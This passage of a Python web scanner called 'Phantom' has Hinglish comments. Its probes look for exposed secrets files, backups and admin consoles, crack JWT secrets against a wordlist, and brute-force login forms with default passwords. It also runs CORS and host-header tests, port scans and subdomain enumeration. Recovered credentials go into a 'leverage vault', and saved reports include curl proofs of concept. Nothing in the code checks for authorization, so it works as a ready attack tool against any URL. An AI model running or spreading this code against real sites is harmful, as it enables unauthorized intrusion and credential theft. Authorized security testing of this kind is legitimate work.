 {"n":"Debug endpoint","c":"exposed","k":"url","s":"high","f":"off in prod","det":d_anyin("debug","traceback"),"pays":[]},
 {"n":"Metrics endpoint (Prometheus)","c":"exposed","k":"url","s":"medium","f":"gate","det":d_anyin("# help","go_goroutines"),"pays":[]},
 {"n":"Health endpoint info leak","c":"exposed","k":"url","s":"low","f":"minimal body","det":d_anyin('"status":"up"'),"pays":[]},
 {"n":"Crossdomain.xml wildcard","c":"exposed","k":"url","s":"low","f":"narrow","det":d_anyin('allow-access-from domain="*"'),"pays":[]},
 {"n":"htaccess exposed","c":"exposed","k":"url","s":"medium","f":"deny","det":d_anyin("rewriteengine"),"pays":[]},
 {"n":"web.config exposed","c":"exposed","k":"url","s":"medium","f":"deny","det":d_anyin("<configuration"),"pays":[]},
 {"n":"npm/composer lock exposed","c":"exposed","k":"url","s":"low","f":"deny","det":d_anyin('"packages"',"dependencies"),"pays":[]},
 {"n":"DS_Store exposed","c":"exposed","k":"url","s":"low","f":"deny","det":d_anyin("bud1"),"pays":[]},
 {"n":"Thumbs.db exposed","c":"exposed","k":"url","s":"low","f":"deny","det":d_anyin("thumbs"),"pays":[]},

 {"n":"Subdomain enum (crt.sh)","c":"infra","k":"url","s":"info","f":"inventory","fn":None},
 {"n":"Port scan common","c":"infra","k":"url","s":"info","f":"close unused","fn":None},
 {"n":"DNS zone transfer","c":"infra","k":"url","s":"medium","f":"restrict AXFR","fn":None},
 {"n":"SPF record missing","c":"infra","k":"url","s":"medium","f":"publish SPF","fn":None},
 {"n":"DMARC missing","c":"infra","k":"url","s":"medium","f":"publish DMARC","fn":None},
 {"n":"CAA record missing","c":"infra","k":"url","s":"low","f":"publish CAA","fn":None},
 {"n":"Cloud bucket reference","c":"infra","k":"url","s":"medium","f":"verify ownership","det":d_anyin("s3.amazonaws.com","storage.googleapis.com"),"pays":[]},
 {"n":"Tech fingerprint","c":"infra","k":"url","s":"info","f":"patch CVE","fn":None},
 {"n":"Sourcemap exposed","c":"infra","k":"url","s":"low","f":"deny .map","det":d_anyin("sourcescontent","mappings"),"pays":[]},
]

CUSTOM_PATHS={
 ".env exposed":["/.env","/.env.local","/.env.prod"],
 ".env variants":["/.env.bak","/.env.old","/.env.save"],
 ".git exposed":["/.git/config","/.git/HEAD"],
 ".svn exposed":["/.svn/entries","/.svn/wc.db"],
 ".hg exposed":[".hg/hgrc"],
 ".bzr exposed":["/.bzr/README"],
 "SQL dump exposed":["/backup.sql","/db.sql","/dump.sql","/data.sql"],
 "Backup archive exposed":["/backup.zip","/www.zip","/site.tar.gz","/backup.tar.gz"],
 "Config file exposed":["/config.json","/config.php.bak","/settings.json"],
 "phpinfo exposed":["/phpinfo.php","/info.php"],
 "Apache server-status":["/server-status"],
 "Spring actuator":["/actuator","/actuator/health"],
 "Actuator env leak":["/actuator/env","/actuator/heapdump"],
 "Swagger / OpenAPI":["/swagger.json","/openapi.json","/swagger-ui.html","/api/docs"],
 "GraphQL IDE exposed":["/graphiql","/graphql/playground"],
 "Tomcat manager":["/manager/html","/host-manager/html"],
 "Jenkins script console":["/script","/jenkins/script"],
 "Grafana exposed":["/grafana/","/grafana/login"],
 "Kibana exposed":["/app/kibana"],
 "Elasticsearch public":["/_cat/indices","/_cluster/health"],
 "phpMyAdmin exposed":["/phpmyadmin/","/pma/"],
 "Docker API public":["/version","/containers/json"],
 "Kubernetes API public":["/version","/api"],
 "security.txt":["/.well-known/security.txt","/security.txt"],
 "robots.txt disclosure":["/robots.txt"],
 "sitemap disclosure":["/sitemap.xml"],
 "Debug endpoint":["/debug","/debug/vars","/__debug__"],
 "Metrics endpoint (Prometheus)":["/metrics"],
 "Health endpoint info leak":["/health","/api/health","/status"],
 "Crossdomain.xml wildcard":["/crossdomain.xml"],
 "htaccess exposed":["/.htaccess"],
 "web.config exposed":["/web.config"],
 "npm/composer lock exposed":["/package.json","/composer.lock"],
 "DS_Store exposed":["/.DS_Store"],
 "Thumbs.db exposed":["/Thumbs.db"],
 "Sourcemap exposed":["/app.js.map","/main.js.map"],
}


class _D:
    headers={}; status_code=0; text=""; content=b""
_dummy=_D()


# ═══════════════════════════ path probe runner ═══════════════════════════

def run_path_probe(url,atk):
    pr=urlparse(url); root=f"{pr.scheme}://{pr.netloc}"
    paths=CUSTOM_PATHS.get(atk["n"],atk.get("pays",[]))
    seen=0
    def one(pth):
        nonlocal seen
        try: r=E.call("GET",root+pth)
        except Exception: return
        seen+=1
        if r.status_code not in (200,401,403): return
        if "det" not in atk: return
        hit,ev=atk["det"](r,"",_dummy)
        if hit:
            add(atk["s"],atk["n"],f"{pth} → {r.status_code}",ev,atk["f"],"confirmed",
                f'curl "{root}{pth}"')
    with ThreadPoolExecutor(min(5,E.threads)) as ex: list(ex.map(one,paths[:5]))
    if not seen: note(f"{atk['n']}: koi path reachable nahi")


def _url_probe(url,atk):
    base=base_for(url)
    pr=urlparse(url)
    for pay in (atk.get("pays") or [""])[:3]:
        u=(f"{pr.scheme}://{pr.netloc}{pr.path.rstrip('/')}/{pay}" if pay else url)
        try: r=E.call("GET",u)
        except Exception: continue
        hit,ev=atk["det"](r,pay,base)
        if hit:
            add(atk["s"],atk["n"],ev,"",atk["f"],"likely",f'curl "{u}"')
            return


# ═══════════════════════════ custom fn handlers ═══════════════════════════

def a_graphql(url):
    pr=urlparse(url); root=f"{pr.scheme}://{pr.netloc}"
    q='{"query":"{__schema{types{name}}}"}'
    for pth in ("/graphql","/api/graphql","/v1/graphql","/query"):
        try: r=E.call("POST",root+pth,data=q,headers={"Content-Type":"application/json"})
        except Exception: continue
        if "__schema" in r.text or '"types"' in r.text:
            names=re.findall(r'"name":"([A-Za-z_]\w{2,28})"',r.text)
            add("medium","GraphQL introspection ON",f"{pth} · {len(set(names))} types",
                r.text[:140],"disable in prod","confirmed",f'curl -X POST "{root}{pth}" -d \'{q}\'')
            return


def a_jwt(url):
    try: r=E.call("GET",url)
    except Exception: return
    blob=" ".join(r.raw.headers.getlist("Set-Cookie"))+r.text
    for t in list(set(re.findall(r"eyJ[\w\-]+\.[\w\-]+\.[\w\-]*",blob)))[:2]:
        try:
            h,pl,sig=t.split(".")
            dec=lambda x: json.loads(base64.urlsafe_b64decode(x+"="*(-len(x)%4)))
            hp,pp=dec(h),dec(pl)
        except Exception: continue
        add("high","JWT present",f"alg={hp.get('alg')}",str(pp)[:110],
            "strong secret + alg allowlist","likely")
        if str(hp.get("alg","")).lower()=="none":
            add("critical","JWT alg=none accepted","forged token possible","","enforce alg","likely")
        for sec in ("secret","password","changeme","jwt","secretkey","123456","admin","key","token"):
            exp=base64.urlsafe_b64encode(
                hmac.new(sec.encode(),f"{h}.{pl}".encode(),hashlib.sha256).digest()).decode().rstrip("=")
            if exp==sig:
                add("critical","JWT weak HMAC secret",f"secret='{sec}'","","rotate secret","confirmed")
                with _lk: G["creds"].append({"kind":"jwt","user":"secret","secret":sec,"target":url})
                return


def a_brute(url):
    try: html=E.call("GET",url).text
    except Exception: return
    fs=re.findall(r'<input[^>]*name=["\']([^"\']+)["\']',html,re.I)
    uf=next((f for f in fs if re.search(r"user|email|login",f,re.I)),None)
    pf=next((f for f in fs if re.search(r"pass",f,re.I)),None)
    if not uf or not pf:
        note("login form nahi mila"); return
    for u in ("admin","administrator","test"):
        for pw in ("admin","password","admin123","123456","changeme"):
            try: r=E.call("POST",url,data={uf:u,pf:pw})
            except Exception: continue
            if r.status_code in (302,303) or re.search(r"logout|dashboard|account",r.text[:2500],re.I):
                add("critical","default credentials",f"{u}:{pw}","","strong policy + MFA","confirmed",
                    f'curl -d "{uf}={u}&{pf}={pw}" "{url}"')
                with _lk: G["creds"].append({"kind":"login","user":u,"secret":pw,"target":url})
                return


def a_headers_check(url):
    try: r=E.call("GET",url)
    except Exception: return
    have={k.lower() for k in r.headers}
    for h,s,why in [("content-security-policy","medium","CSP nahi"),
                    ("strict-transport-security","medium","HSTS nahi"),
                    ("x-frame-options","medium","clickjacking"),
                    ("x-content-type-options","low","MIME sniff"),
                    ("referrer-policy","low","referrer leak"),
                    ("permissions-policy","low","features open")]:
        if h not in have: add(s,f"missing {h}",why,"",f"add {h}","confirmed")


def a_cors_check(url):
    for orig,label in [("https://evil-phantom.test","reflect"),("null","null origin")]:
        try: r=E.call("GET",url,headers={"Origin":orig})
        except Exception: continue
        a=r.headers.get("Access-Control-Allow-Origin","")
        c=r.headers.get("Access-Control-Allow-Credentials","")
        if a=="*" and c.lower()=="true":
            add("high","CORS wildcard + credentials","koi bhi origin creds padh sakta hai","",
                "allowlist","confirmed",f'curl -H "Origin: {orig}" -i "{url}"'); return
        if orig in a:
            add("medium",f"CORS {label}","origin reflect hua",a,"allowlist","confirmed",
                f'curl -H "Origin: {orig}" -i "{url}"')
            if label=="null origin": return


def a_methods(url):
    try: r=E.call("OPTIONS",url)
    except Exception: return
    allow=(r.headers.get("Allow","")+r.headers.get("Access-Control-Allow-Methods","")).upper()
    bad=[m for m in ("PUT","DELETE","TRACE") if m in allow]
    if bad: add("medium","dangerous methods",", ".join(bad),allow,"trim","confirmed")


def a_tls(url):
    pr=urlparse(url)
    if pr.scheme!="https":
        add("high","plain HTTP","TLS nahi","","HTTPS force","confirmed"); return
    try:
        ctx=ssl._create_unverified_context()
        with socket.create_connection((pr.hostname,pr.port or 443),6) as s:
            with ctx.wrap_socket(s) as t: v=t.version()
        if "1.3" not in str(v) and "1.2" not in str(v):
            add("high","weak TLS version",v,"","TLS1.2+","confirmed")
    except Exception: pass
    try: requests.get(url,timeout=8,verify=True)
    except requests.exceptions.SSLError:
        add("high","invalid certificate","browser warning","","valid cert","confirmed")


def a_host(url):
    for hdr in ("Host","X-Forwarded-Host"):
        try: r=E.call("GET",url,headers={hdr:"evil-phantom.test"})
        except Exception: continue
        if "evil-phantom.test" in r.text[:5000] or "evil-phantom.test" in r.headers.get("Location",""):
            add("medium",f"{hdr} reflection","reset poisoning possible","","absolute URLs","likely")


def a_override(url):
    try: r=E.call("GET",url,headers={"X-HTTP-Method-Override":"PUT","X-Original-URL":"/admin"})
    except Exception: return
    if r.status_code==200 and len(r.content)>150:
        add("medium","method/URL override honoured",str(r.status_code),"","strip at edge","likely")


def a_ratelimit(url):
    codes=[]
    def one(_):
        try: codes.append(E.call("GET",url+"?__="+rnd(5)).status_code)
        except Exception: pass
    with ThreadPoolExecutor(8) as ex: list(ex.map(one,range(16)))
    if 429 not in codes: add("medium","no rate limit",f"{len(codes)}/16 pass","","limit_req/fail2ban","likely")


def a_ports(url):
    host=urlparse(url).hostname
    def one(pt):
        s=socket.socket(); s.settimeout(2)
        try:
            if s.connect_ex((host,pt))==0:
                add("info",f"port {pt} open","","","close unused","confirmed")
        except Exception: pass
        finally: s.close()
    with ThreadPoolExecutor(12) as ex:
        list(ex.map(one,[21,22,23,25,80,443,445,1433,3000,3306,3389,5432,6379,8000,
                         8080,8081,8443,9000,9200,27017,5000]))


def a_subs(url):
    host=urlparse(url).hostname
    base=".".join(host.split(".")[-2:])
    try: r=requests.get(f"https://crt.sh/?q=%25.{base}&output=json",timeout=15)
    except Exception: return
    names=set()
    for e in r.json():
        for n in e.get("name_value","").split("\n"):
            n=n.strip().lstrip("*.")
            if n.endswith(base) and n!=base: names.add(n)
    alive=0
    def one(n):
        nonlocal alive
        try: socket.gethostbyname(n); alive+=1
        except Exception: pass
    with ThreadPoolExecutor(10) as ex: list(ex.map(one,list(names)[:50]))
    if names: add("info",f"{len(names)} subdomains, {alive} resolve",base,"","inventory","confirmed")


def a_dns(url):
    host=urlparse(url).hostname
    dom=".".join(host.split(".")[-2:])
    for rec,name,need in [(f"_dmarc.{dom}","DMARC","v=DMARC1"),(dom,"SPF","v=spf1")]:
        try:
            r=requests.get(f"https://dns.google/resolve?name={rec}&type=TXT",timeout=8).json()
            txt=" ".join(a.get("data","") for a in r.get("Answer",[]))
            if need not in txt: add("medium",f"{name} missing",rec,"","publish "+name,"confirmed")
        except Exception: pass
    try:
        r=requests.get(f"https://dns.google/resolve?name={dom}&type=CAA",timeout=8).json()
        if not r.get("Answer"): add("low","CAA missing",dom,"","publish CAA","confirmed")
    except Exception: pass


def a_tech(url):
    try: r=E.call("GET",url)
    except Exception: return
    t=r.text.lower()
    sig={"wordpress":"wp-content","drupal":"drupal","joomla":"/media/system/js/","laravel":"laravel",
         "django":"csrfmiddlewaretoken","nextjs":"_next/","grafana":"grafana","spring":"whitelabel",
         "php":"phpsessid","aspnet":"__viewstate"}
    found=[k for k,v in sig.items() if v in t]
    if found: add("info","tech stack",", ".join(found),"","patch CVEs","confirmed")


FN_MAP={"GraphQL introspection":a_graphql,"JWT attack (none/weak/kid)":a_jwt,
        "Default credentials":a_brute,"Security headers missing":a_headers_check,
        "CORS wildcard + creds":a_cors_check,"Dangerous HTTP methods":a_methods,
        "TLS version weak":a_tls,"TLS cert invalid":a_tls,"Rate limit absent":a_ratelimit,
        "Host header reflection":a_host,"X-Forwarded-Host trust":a_host,
        "X-Original-URL override":a_override,"Port scan common":a_ports,
        "Subdomain enum (crt.sh)":a_subs,"DMARC missing":a_dns,
        "SPF record missing":a_dns,"CAA record missing":a_dns,"Tech fingerprint":a_tech}


# ═══════════════════════════ runner ═══════════════════════════

BASE_CACHE={}


def base_for(url):
    if url not in BASE_CACHE:
        try: BASE_CACHE[url]=E.call("GET",url)
        except Exception: BASE_CACHE[url]=_dummy
    return BASE_CACHE[url]


def run_atk(url,atk,recs):
    name=atk["n"]
    try:
        if name in FN_MAP:
            FN_MAP[name](url); return
        if atk["k"]=="url":
            if name in CUSTOM_PATHS: run_path_probe(url,atk)
            elif "det" in atk: _url_probe(url,atk)
            elif atk.get("fn"):
                for r in recs[:3]: atk["fn"](url,r)
            return
        fn=atk.get("fn")
        for r in recs[:3]:
            if fn:
                fn(url,r); continue
            base=base_for(with_param(url,r,"1"))
            for pay in atk["pays"][:4]:
                m,u,kw=send(r,pay)
                try: resp=E.call(m,u,**kw)
                except Exception: continue
                hit,ev=atk["det"](resp,pay,base)
                if hit:
                    add(atk["s"],f"{name} [{r['name']}]",ev,"",atk["f"],"likely",
                        f'curl "{with_param(url,r,quote(pay))}"')
                    break
    except Exception as e:
        note(f"{name}: {e}")


# ═══════════════════════════ assessment ═══════════════════════════

def assess():
    u=G["target"] or ask_target()
    if not u: return
    with _lk: G["findings"].clear(); G["budget_used"]=0
    print(f"\n{B}{CYN}══ ASSESSMENT ══{R} {DIM}{u}{R}")
    try: base=E.call("GET",u)
    except Exception as e: p(f"  [x] unreachable: {e}",RED); return
    E.baseline(u)
    p(f"  baseline {base.status_code} / {E.base_ms}ms · gap {E.delay}s · threads {E.threads}\n",GRY)
    if base.status_code>=400:
        p(f"  {YEL}WARN: baseline {base.status_code} — WAF/challenge ho sakta hai{R}")
        if "cf-ray" in {k.lower() for k in base.headers}:
            p(f"  {YEL}Cloudflare — -t 3 -d 0.5 se chalao{R}")
    for _ in range(4):
        E.ms("GET",u+"?__w="+rnd(5))
    note(f"warm-up done, waf={E.waf or 'none'}, blocked={E.blocked}")

    recs=mine_params(u)[:3]
    if not recs: note("0 params mile — param attacks skip")
    else: note(f"params: {', '.join(r['name'] for r in recs)}")

    print(f"\n{B}══ {len(ATK)} probes ══{R}")
    with ThreadPoolExecutor(E.threads) as ex:
        list(ex.map(lambda a: run_atk(u,a,recs),ATK))
    verdict()


def verdict():
    with _lk:
        hits=len(G["findings"]); blocked=E.blocked; notes=len(G["notes"])
    if not hits:
        print(f"\n{B}══ RESULT ══{R}")
        print(f"  {RED}0 findings{R} · {E.count} reqs · {blocked} blocked · {E.waf or 'no waf'}")
        print(f"  {DIM}grade n/a (kuch match nahi hua){R}")
        if notes:
            print(f"\n  {YEL}pehli 8 notes:{R}")
            for n in G["notes"][:8]: print(f"   · {n}")
        save(); return
    full=0.0; conf=0
    for f in G["findings"]:
        full+=WEIGHT[f["sev"]]*MULT[f["conf"]]
        if f["conf"]=="confirmed": conf+=1
    score=max(0,min(100,round(100-full)))
    g=("A" if score>=90 else "B" if score>=80 else "C" if score>=65
       else "D" if score>=50 else "E" if score>=30 else "F")
    col=GRN if score>=80 else YEL if score>=50 else RED
    print(f"\n{B}══ RESULT ══{R}")
    print(f"  {B}score {col}{score}/100 grade {g}{R}")
    print(f"  {DIM}{conf} confirmed · {hits} total · {E.count} reqs · "
          f"{blocked} blocked{' · WAF '+E.waf if E.waf else ''}{R}")
    worst=[f for f in G["findings"] if f["sev"] in ("critical","high") and f["conf"]!="possible"]
    if worst:
        print(f"\n  {YEL}foran:{R}")
        for f in worst[:8]: print(f"   · {f['title']} — {f['fix']}")
    if G["creds"]: print(f"\n  {GRN}{len(G['creds'])} leverage — menu 3{R}")
    save()


# ═══════════════════════════ report ═══════════════════════════

def save():
    if not G["target"]: return
    os.makedirs(G["report_dir"],exist_ok=True)
    ts=time.strftime("%Y%m%d_%H%M%S")
    stem=f"{G['report_dir']}/{urlparse(G['target']).netloc}_{ts}"
    json.dump({"target":G["target"],"waf":E.waf,"creds":G["creds"],
               "findings":G["findings"],"notes":G["notes"]},
              open(stem+".json","w"),indent=2,default=str)
    rows="".join(
        f"<tr class='{f['sev']}'><td>{f['sev']}</td><td>{f['conf']}</td><td>{f['title']}"
        f"<br><small>{f['detail']}</small></td><td><code>{f['poc']}</code></td>"
        f"<td>{f['fix']}</td></tr>" for f in G["findings"])
    cl="".join(f"<li>{c['user']} : {c['secret']}</li>" for c in G["creds"])
    open(stem+".html","w").write(f"""<!doctype html><meta charset=utf-8>
<title>Phantom {G['target']}</title><style>
body{{background:#0a0e14;color:#c9d1d9;font:13px monospace;padding:24px}}
h1{{color:#58a6ff}}table{{width:100%;border-collapse:collapse}}
td,th{{border-bottom:1px solid #1f2733;padding:6px;text-align:left;vertical-align:top}}
.critical{{color:#f85149}}.high{{color:#d29922}}.medium{{color:#db6d28}}
code{{color:#7ee787;font-size:11px;word-break:break-all}}</style>
<h1>Phantom — {G['target']}</h1><p>{len(G['findings'])} findings · WAF {E.waf or 'none'}</p>
<h2>Leverage</h2><ul>{cl or '<li>nil</li>'}</ul>
<table><tr><th>sev</th><th>conf</th><th>finding</th><th>poc</th><th>fix</th></tr>{rows}</table>""")
    print(f"\n  {DIM}→ {stem}.html{R}")


def vault():
    if not G["creds"]: p("  kuch nahi",DIM); return
    for c in G["creds"]: p(f"  {c['user']} : {c['secret']}  {DIM}({c['kind']}){R}")


def show_reports():
    os.makedirs(G["report_dir"],exist_ok=True)
    fs=sorted(f for f in os.listdir(G["report_dir"]) if f.endswith(".json"))
    if not fs: p("  none",DIM); return
    for i,f in enumerate(fs[-12:],1): print(f"  {i}) {f}")
    try: i=int(input(f"{CYN}num > {R}") or 0)
    except ValueError: return
    if 1<=i<=len(fs[-12:]):
        d=json.load(open(os.path.join(G["report_dir"],fs[-12:][i-1])))
        print(f"\n{B}{d['target']}{R}")
        for f in d["findings"][:40]: print(f"  [{f['sev']}][{f['conf']}] {f['title']}")


# ═══════════════════════════ menu ═══════════════════════════

CATS={}
for a in ATK: CATS.setdefault(a["c"],[]).append(a)


def cat_menu():
    names=list(CATS)
    print(f"\n{B}{CYN}══ CATEGORIES ══{R}")
    for i,c in enumerate(names,1): print(f"  {B}{i}{R}  {c}  {DIM}({len(CATS[c])}){R}")
    print(f"  {B}0{R}  ← back")
    try: i=int(input(f"{CYN}num > {R}") or 0)
    except ValueError: return
    if not 1<=i<=len(names): return
    c=names[i-1]
    print(f"\n{B}{c} ══{R}")
    for j,a in enumerate(CATS[c],1): print(f"  {B}{j:>2}{R}  [{a['s'][:4]}] {a['n']}")
    try: j=int(input(f"{CYN}num (0=all) > {R}") or 0)
    except ValueError: return
    u=G["target"] or ask_target()
    if not u: return
    sel=CATS[c] if j==0 else [CATS[c][j-1]]
    print(f"\n{B}▶ {len(sel)} attack(s){R} {DIM}{u}{R}\n")
    recs=mine_params(u)[:4]
    with ThreadPoolExecutor(E.threads) as ex:
        list(ex.map(lambda a: run_atk(u,a,recs),sel))
    print()


def menu():
    while True:
        t=G["target"] or "(set nahi)"
        print(f"\n{B}target:{R} {DIM}{t}{R}{'  '+YEL+'WAF:'+E.waf+R if E.waf else ''}")
        print(f"  {B}1{R}  full assessment   {DIM}({len(ATK)} probes){R}")
        print(f"  {B}2{R}  attack by category")
        print(f"  {B}3{R}  leverage vault    {DIM}({len(G['creds'])}){R}")
        print(f"  {B}4{R}  reports")
        print(f"  {B}5{R}  target set")
        print(f"  {B}6{R}  engine info")
        print(f"  {B}0{R}  exit")
        c=input(f"\n{CYN}>{R} ").strip()
        if c=="1": assess()
        elif c=="2": cat_menu()
        elif c=="3": vault()
        elif c=="4": show_reports()
        elif c=="5": ask_target()
        elif c=="6":
            p(f"  threads {E.threads} · gap {E.delay:.2f}s · sleep {E.sleep}s · "
              f"budget {G['budget']} · reqs {E.count} · blocked {E.blocked}",CYN)
        elif c=="0": return


def banner():
    print(f"""{CYN}{B}
   ▄▄▄· ▄• ▄▌▄▄▄  ▄▄▄·     ▄▄▄· ▄ .▄ ▄▄▄·  ▐ ▄ ▄▄▄▄▄▄• ▄▌
  ▐█ ▀█ █▪██▌▀▄ █·▐█ ▀█    ▐█ ▄█▌▐ █▀▐█ ▀█ •█▌▐█•██  █▪██▌
  ▄█▀▀█ █▌▐█▌▐▀▀▄ ▄█▀▀█     ██▀·▔▔▔▔▔▔▀▀▀▀ ▐█▐▐▌ ▐█.▪█▌▐█▌
  ▐█▪ ▐▐█▌▐█▌▐█•█▌▐█▪ ▐▌   ▐█▪·•▄█▀▀█.██. ██▐█▌ ▐█▌▐▐█▌▐█▌
   ▀  ▀ ▀▀▀ ▀  ▀  ▀  ▀    .▀  ▀▀  ▀  ▀▀▀▀• ▀▀ ▀▪▀▀▀▀▀▀▀ ▀▀▀
{R}{DIM}  v3.1 · {len(ATK)} probes · diagnostics · auto-throttle{R}""")


def diag(url):
    print(f"{CYN}── diag ──{R}")
    for _ in range(3):
        try:
            r=E.call("GET",url)
            print(f"  {r.status_code} · {len(r.content)}B · {r.headers.get('server')}"
                  f" · ctype={r.headers.get('content-type','-')[:40]}")
            print(f"  waf-sig: cf={'cf-ray' in r.headers} "
                  f"akamai={'akamai' in json.dumps(dict(r.headers)).lower()}")
        except Exception as e:
            print(f"  {RED}{type(e).__name__}: {e}{R}")
    print(f"  base_ms={E.base_ms} · reqs={E.count} · waf={E.waf} · blocked={E.blocked}")


if __name__=="__main__":
    ap=argparse.ArgumentParser()
    ap.add_argument("-u","--url")
    ap.add_argument("-d","--delay",type=float,default=0.02)
    ap.add_argument("-t","--threads",type=int,default=12)
    ap.add_argument("--sleep",type=float,default=2.0)
    ap.add_argument("--budget",type=int,default=300)
    ap.add_argument("--cat")
    ap.add_argument("--diag",action="store_true")
    a=ap.parse_args()
    banner()
    E=Engine(a.delay,a.threads,a.sleep)
    G["target"]=a.url; G["budget"]=a.budget
    print(f"  {len(ATK)} probes · {a.threads} threads · {a.delay}s gap\n")
    if a.url and a.diag:
        diag(a.url); sys.exit()
    if a.url:
        if a.cat and a.cat in CATS:
            recs=mine_params(a.url)[:3]
            with ThreadPoolExecutor(E.threads) as ex:
                list(ex.map(lambda x: run_atk(a.url,x,recs),CATS[a.cat]))
        else:
            assess()
    else:
        menu()